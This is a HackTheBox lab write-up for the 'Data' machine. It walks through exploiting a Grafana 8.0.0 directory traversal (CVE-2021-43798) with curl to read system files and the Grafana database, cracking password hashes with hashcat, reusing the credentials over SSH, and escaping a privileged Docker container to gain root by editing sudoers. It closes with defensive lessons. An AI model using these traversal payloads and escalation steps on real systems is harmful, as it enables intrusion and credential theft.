# Data — HackTheBox Machine Write-Up
![](images/1.png)
**Platform:** HackTheBox  
**Machine:** Data  
**Difficulty:** Easy  
**Operating System:** Linux  
**Main Vulnerabilities:** CVE-2021-43798 — Grafana Directory Traversal, Docker Privileged Container Misconfiguration

> **Disclaimer:** This walkthrough is intended for educational purposes and authorized penetration-testing environments only.

---
![](images/2.png)
## 1. Reconnaissance

### Initial Port Scanning

I began with a full TCP port scan to identify the services exposed by the target.

```bash
iamwhoiam@stp369:~/HTB/Data$ nmap -p- -vvv --min-rate 10000 <TARGET_IP>
```

The scan identified two open TCP ports:

| Port | Service | Description |
|---|---|---|
| 22 | SSH | OpenSSH 7.6p1 Ubuntu |
| 3000 | HTTP | Web application |

I followed up with a service and default-script scan to collect more information.

```bash
iamwhoiam@stp369:~/HTB/Data$ nmap -p 22,3000 -sC -sV <TARGET_IP>
```

The results showed:

- SSH running OpenSSH 7.6p1 on Ubuntu.
- An HTTP service on port 3000.
- The web application redirected visitors to `/login`.

The HTTP service was not immediately identified by Nmap, so I investigated it through a browser.

### Investigating the Network Path

The scan suggested that the web application might be running inside a container.

To examine the network path, I used `lft` against both services.

```bash
iamwhoiam@stp369:~/HTB/Data$ sudo lft <TARGET_IP>:22
```

```bash
iamwhoiam@stp369:~/HTB/Data$ sudo lft <TARGET_IP>:3000
```

The results showed an additional hop when accessing port 3000 compared with SSH. This suggested that the web application was running in a separate container.

---

## 2. Web Enumeration — Grafana

### Identifying the Application

Visiting the target on port 3000 revealed a Grafana login page.

The version displayed in the application footer was **Grafana 8.0.0**.

The response headers also confirmed that the application redirected unauthenticated visitors to `/login`.

Since the application version was relatively old, I searched for known vulnerabilities affecting Grafana 8.0.0.

### CVE-2021-43798 — Directory Traversal

The investigation led to **CVE-2021-43798**, a directory traversal vulnerability affecting several Grafana releases.

The vulnerability affects Grafana versions from 8.0.0-beta1 through 8.3.0, excluding versions that received the relevant security fixes.

An attacker can exploit vulnerable plugin endpoints to access files outside the intended plugin directory.

The vulnerable URL structure is:

```text
http://<TARGET_IP>:3000/public/plugins/<plugin-name>/
```

By supplying directory traversal sequences, it may be possible to access files elsewhere on the server.

### Testing File Read Access

I tested the vulnerability by attempting to read `/etc/passwd`.

```bash
iamwhoiam@stp369:~/HTB/Data$ curl --path-as-is http://<TARGET_IP>:3000/public/plugins/alertlist/../../../../../../../../etc/passwd
```

The response returned the contents of `/etc/passwd`.

This confirmed that the directory traversal vulnerability was exploitable.

The returned file also showed that the Grafana application was running in a containerized environment.

---

## 3. Extracting Grafana Configuration

After confirming arbitrary file read access, I examined the Grafana configuration to identify its database location and possible credentials.

### Reading grafana.ini

The main configuration file is located at:

```text
/etc/grafana/grafana.ini
```

I retrieved it using the vulnerable endpoint:

```bash
iamwhoiam@stp369:~/HTB/Data$ curl --path-as-is http://<TARGET_IP>:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini
```

The configuration was mostly default. However, two important settings were identified.

The database configuration used SQLite:

```ini
[database]
;type = sqlite3
;name = grafana
;path = grafana.db
```

The application data directory was configured as:

```ini
[paths]
;data = /var/lib/grafana
```

Combining these settings revealed the database location:

```text
/var/lib/grafana/grafana.db
```

### Downloading the Database

I used the same directory traversal vulnerability to retrieve the SQLite database.

```bash
iamwhoiam@stp369:~/HTB/Data$ curl --path-as-is http://<TARGET_IP>:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db -o grafana.db
```

I verified the downloaded file:

```bash
iamwhoiam@stp369:~/HTB/Data$ file grafana.db
```

The output identified it as an SQLite 3 database.

---

## 4. Extracting User Credentials

### Enumerating the SQLite Database

I opened the downloaded database using SQLite.

```bash
iamwhoiam@stp369:~/HTB/Data$ sqlite3 grafana.db
```

To list the available tables:

```sql
.tables
```

Among the listed tables, the `user` table was particularly interesting.

I enabled column headers and queried the user records:

```sql
.headers on
SELECT * FROM user;
```

The database contained two accounts:

| Username | Email | Role |
|---|---|---|
| admin | admin@localhost | Administrator |
| boris | boris@data.vl | Standard user |

### Extracting Password Hashes

Grafana stores password hashes using a salted PBKDF2-HMAC-SHA256 format.

I extracted the usernames, password hashes, and salts:

```sql
SELECT login,password,salt FROM user;
```

The relevant values were:

**Admin**

```text
Hash: 7a919e4bbe95cf5104edf354ee2e6234efac1ca1f81426844a24c4df6131322cf3723c92164b6172e9e73faf7a4c2072f8f8
Salt: YObSoLj55S
```

**Boris**

```text
Hash: dc6becccbb57d34daf4a4e391d2015d3350c60df3608e9e99b5291e47f3e5cd39d156be220745be3cbe49353e35f53b51da8
Salt: LCBhdtJWjl
```

### Preparing the Hashes

The extracted values needed to be converted into a format accepted by Hashcat.

I saved the hash and salt pairs into a file:

```bash
iamwhoiam@stp369:~/HTB/Data$ nano grafana.hash_salt
```

File contents:

```text
7a919e4bbe95cf5104edf354ee2e6234efac1ca1f81426844a24c4df6131322cf3723c92164b6172e9e73faf7a4c2072f8f8,YObSoLj55S
dc6becccbb57d34daf4a4e391d2015d3350c60df3608e9e99b5291e47f3e5cd39d156be220745be3cbe49353e35f53b51da8,LCBhdtJWjl
```

I then used the `grafana2hashcat.py` conversion script.

```bash
iamwhoiam@stp369:~/HTB/Data$ uv run grafana2hashcat.py grafana.hash_salt
```

The conversion produced Hashcat-compatible hashes:

```text
sha256:10000:WU9iU29MajU1Uw==:epGeS76Vz1EE7fNU7i5iNO+sHKH4FCaESiTE32ExMizzcjySFkthcunnP696TCBy+Pg=

sha256:10000:TENCaGR0SldqbA==:3GvszLtX002vSk45HSAV0zUMYN82COnpm1KR5H8+XNOdFWviIHRb48vkk1PjX1O1Hag=
```

I saved the converted hashes into a separate file named `grafana.hashes`.

### Cracking the Password

The converted hashes use PBKDF2-HMAC-SHA256, which corresponds to Hashcat mode `10900`.

I used the RockYou wordlist to attempt password recovery.

```bash
iamwhoiam@stp369:~/HTB/Data$ hashcat -m 10900 grafana.hashes /usr/share/wordlists/rockyou.txt
```

Hashcat successfully recovered Boris's password:

<text>**Username:** `boris`</text>

<text>**Password:** `beautiful1`</text>

The administrator hash was not cracked during this attempt.

---

## 5. Initial Access — SSH as Boris

Since Grafana was running inside a container, I wanted to check whether the recovered credentials were also valid on the underlying Linux host.

First, I tested the SSH credentials using NetExec.

```bash
iamwhoiam@stp369:~/HTB/Data$ netexec ssh <TARGET_IP> -u boris -p beautiful1
```

The result confirmed successful authentication and shell access.

### Connecting Through SSH

I connected to the target using the recovered credentials.

```bash
iamwhoiam@stp369:~/HTB/Data$ ssh boris@<TARGET_IP>
```

After entering the password, I received a shell:

```text
boris@data:~$
```

This confirmed that the Grafana password had been reused for the Linux account.

### Retrieving the User Flag

The user flag was located in Boris's home directory.

```bash
boris@data:~$ cat user.txt
```

The flag was successfully retrieved.

---

## 6. Privilege Escalation — Docker Misconfiguration

### Checking Sudo Permissions

After obtaining access as `boris`, I checked the commands available through sudo.

```bash
boris@data:~$ sudo -l
```

The output revealed the following permission:

```text
User boris may run the following commands on localhost:
    (root) NOPASSWD: /snap/bin/docker exec *
```

This meant that Boris could execute Docker commands through sudo without entering a password.

The allowed command was specifically `docker exec`, rather than unrestricted Docker administration.

### Checking Docker Access

I attempted to list running containers directly.

```bash
boris@data:~$ docker ps
```

However, the command failed because Boris did not have permission to access the Docker daemon socket.

I checked the socket permissions:

```bash
boris@data:~$ ls -l /var/run/docker.sock
```

Output:

```text
srw-rw---- 1 root root 0 Jun 16 01:16 /var/run/docker.sock
```

The socket was restricted to root and its group.

### Enumerating Running Processes

Since direct Docker access was unavailable, I examined the running processes.

```bash
boris@data:~$ ps auxww | grep docker
```

The output revealed the Docker daemon and a running Grafana container.

Relevant process information:

```text
root      dockerd
root      containerd
root      docker-proxy
root      containerd-shim-runc-v2
472       grafana-server
```

The container process included this identifier:

```text
e6ff5b1cbc85cdb2157879161e42a08c1062da655f5a6b7e24488342339d4b81
```

I kept this container ID for the next step.

### Inspecting Mounted Filesystems

Next, I examined the mounted filesystems on the host.

```bash
boris@data:~$ mount
```

One particularly important entry was:

```text
/dev/sda1 on / type ext4 (rw,relatime)
```

This indicated that the host's root filesystem was located on `/dev/sda1`.

If the container could access this device with sufficient privileges, the host filesystem could potentially be mounted from inside the container.

---

## 7. Exploiting Docker exec

### Understanding the Docker Options

The `docker exec` command allows a user to execute a process inside an already running container.

Its available options include:

| Option | Purpose |
|---|---|
| `-i` | Keep standard input open |
| `-t` | Allocate a terminal |
| `-u` | Select the user inside the container |
| `-w` | Set the working directory |
| `--privileged` | Give the process extended privileges |

The important option in this scenario was `--privileged`.

Because Boris could execute `docker exec` as root through sudo, it was possible to request a privileged process inside the running container.

### Opening a Root Shell Inside the Container

I executed the following command:

```bash
boris@data:~$ sudo docker exec -it --privileged --user root e6ff5b1cbc85cdb2157879161e42a08c1062da655f5a6b7e24488342339d4b81 bash
```

This provided a root shell inside the Grafana container.

```text
bash-5.1#
```

Although this was root inside the container, it was not yet the host's root shell.

### Mounting the Host Filesystem

The host root partition was `/dev/sda1`, as identified earlier.

Inside the privileged container, I mounted that partition under `/mnt`.

```bash
bash-5.1# mount /dev/sda1 /mnt/
```

I checked the mounted directory:

```bash
bash-5.1# ls /mnt/
```

The output contained the host's main filesystem directories:

```text
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

This confirmed that the host filesystem was accessible from inside the container.

### Retrieving the Root Flag

With the host filesystem mounted, I accessed the root flag directly.

```bash
bash-5.1# cat /mnt/root/root.txt
```

The root flag was successfully retrieved.

---

## 8. Obtaining a Root Shell on the Host

After gaining access to the host filesystem, I could also modify its sudoers configuration.

I inspected the end of the host's sudoers file:

```bash
bash-5.1# tail -2 /mnt/etc/sudoers
```

The existing entry allowed Boris to execute Docker commands as root:

```text
boris ALL = (root) NOPASSWD: /snap/bin/docker exec *
```

I added another rule to allow Boris to execute Bash as root:

```text
boris ALL = (root) NOPASSWD: /bin/bash
```

After returning to the host's SSH session, I checked the updated permissions.

```bash
boris@data:~$ sudo -l
```

The new rule appeared in the output:

```text
User boris may run the following commands on localhost:
    (root) NOPASSWD: /snap/bin/docker exec *
    (root) NOPASSWD: /bin/bash
```

### Root Shell

Finally, I executed Bash through sudo.

```bash
boris@data:~$ sudo bash
```

I verified the resulting privileges:

```bash
root@data:~# id
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

<badge color="success">Root access obtained</badge>
![](images/3.png)
---

## 9. Attack Chain Summary

| Stage | Technique | Result |
|---|---|---|
| Reconnaissance | Nmap and LFT | Identified SSH and Grafana |
| Web enumeration | Grafana version detection | Found Grafana 8.0.0 |
| Initial vulnerability | CVE-2021-43798 | Arbitrary file read |
| Credential discovery | SQLite database extraction | Obtained Boris's password hash |
| Password cracking | Hashcat mode 10900 | Recovered `beautiful1` |
| User access | SSH credential reuse | Shell as `boris` |
| Privilege escalation | Sudo permission on Docker exec | Privileged container access |
| Host filesystem access | Mounting `/dev/sda1` | Access to host root filesystem |
| Root access | Modifying host sudoers | Root shell on the host |

---

## 10. Security Lessons

This machine demonstrates how an outdated web application and poorly restricted container permissions can combine to compromise an entire host.

Important defensive recommendations:

1. **Patch Grafana:** Upgrade to a release that includes the fix for CVE-2021-43798.
2. **Restrict file access:** Prevent application endpoints from exposing sensitive files outside their intended directories.
3. **Protect application databases:** Store Grafana databases with restrictive filesystem permissions.
4. **Use unique credentials:** Avoid reusing application passwords for Linux accounts.
5. **Review sudo rules:** Avoid broad wildcard permissions for Docker commands.
6. **Restrict privileged containers:** Do not allow untrusted users to launch privileged processes inside containers.
7. **Protect host devices:** Prevent containers from accessing host block devices unless explicitly required.
8. **Audit filesystem mounts:** Review which host directories and devices are exposed to containers.

---

## Conclusion

The Data machine demonstrated a practical attack chain involving Grafana and Docker.

The initial foothold came from CVE-2021-43798, which allowed arbitrary file reads through Grafana's plugin endpoint. This exposed the application's SQLite database, from which Boris's password hash was extracted and cracked.

The recovered password also worked for the Linux SSH account, providing user-level access.

Privilege escalation was possible because Boris had passwordless permission to execute Docker commands as root. By launching a privileged process inside the Grafana container and mounting the host's root partition, I gained access to the host filesystem and ultimately obtained root privileges.

The key takeaway is that container isolation is only effective when Docker permissions, privileged execution, and host-device access are properly controlled.
